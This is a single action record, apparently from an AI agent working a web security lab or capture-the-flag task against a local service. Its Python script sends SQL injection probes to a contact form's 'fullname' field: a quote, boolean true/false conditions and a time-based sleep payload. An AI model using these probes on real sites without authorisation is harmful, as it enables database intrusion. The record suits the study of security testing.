# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse\n# 不跟随重定向，直接看原始响应\n\ndef post_raw(fields):\n    body=urllib.parse.urlencode(fields)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=15)\n    c.request('POST','/send.php',body,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); b=r.read().decode(errors='replace'); c.close()\n    return r.status, r.getheader('Location'), ('Contact sent successfully' in b), ('Welcome!' in b), len(b)\n\nbase={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}\nprint('base', post_raw(base))\nprint('quote', post_raw({**base,'fullname':\"test'\"}))\nprint('andtrue', post_raw({**base,'fullname':\"test' and 1=1-- \"}))\nprint('andfalse', post_raw({**base,'fullname':\"test' and 1=2-- \"}))\nprint('sleep', post_raw({**base,'fullname':\"test' and sleep(3)-- \"}))\nPY"},"identifier":"raw_status_no_redirect"}
```

